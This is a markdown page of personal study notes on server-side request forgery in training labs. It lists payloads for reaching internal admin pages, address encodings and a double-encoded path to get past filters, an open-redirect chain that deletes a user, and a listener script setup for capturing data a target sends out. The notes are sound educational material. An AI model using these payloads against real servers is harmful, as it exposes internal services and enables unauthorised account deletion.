[Home](../README.md) / [Nothing Much](README.md)

# SSRF labs

> **In plain words:** Making a server send requests for you.

**On this page:** [What it is](#what-it-is) · [Lab techniques](#lab-techniques) · [Blind SSRF](#blind-ssrf) · [TryHackMe lab](#tryhackme-lab)

## What it is

The attacker makes the server connect to a place it should not. This can expose internal services or send credentials to an outside system. It works because internal systems often trust each other. For the basics, see [SSRF in the OWASP section](../owasp/10-ssrf.md).

A useful tool for seeing incoming requests: [webhook.site](https://webhook.site). Do not send client data to it.

## Lab techniques

### 1. The server itself

1. Change the `stockApi` parameter to `http://127.0.0.1/admin`. The admin page appears.
2. Then use `http://localhost/admin/delete?username=carlos`.

### 2. Another internal system

1. Send the request to Intruder with `stockApi=http://192.168.0.1:8080/admin`.
2. Test the last number of the address from 1 to 254.
3. Use the address that returns 200 to delete `carlos`.

### 3. Blocked words or addresses

- Write `127.0.0.1` another way: `2130706433`, `017700000001` or `127.1`.
- Use your own domain name that points to `127.0.0.1`.
- Use URL encoding or different letter case.
- Use your own URL that redirects to the target. Try different redirect codes, or a change from `http:` to `https:`.

In this lab, `a` is encoded twice:

```text
http://127.1/%2561dmin
```

### 4. Not written yet

*My notes contain only the number for this item.*

### 5. Through an open redirect

The filter allows only the shop's own site, but that site has a redirect:

```text
/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos
```

## Blind SSRF

The server sends the request but does not show you the reply.

- **Detect it:** put your Collaborator address in the `Referer` header and look for a request.
- **Shellshock:** *needs revision.*

## TryHackMe lab

1. Create `server.py`, which saves incoming data to `data.html`.
2. Run it:

```bash
sudo chmod +x server.py && sudo python3 server.py
```

3. Make the target send a request to it.
4. Read `data.html` for information about the server.

Example addresses from the lab:

```text
http://hrms.thm/?url=localhost/url
http://hrms.thm/url.php?id=192.168.2.10/bigImage.jpg
```

---

Previous: [File upload vulnerabilities](02-file-upload.md) | Next: [Authentication vulnerabilities](04-authentication.md)
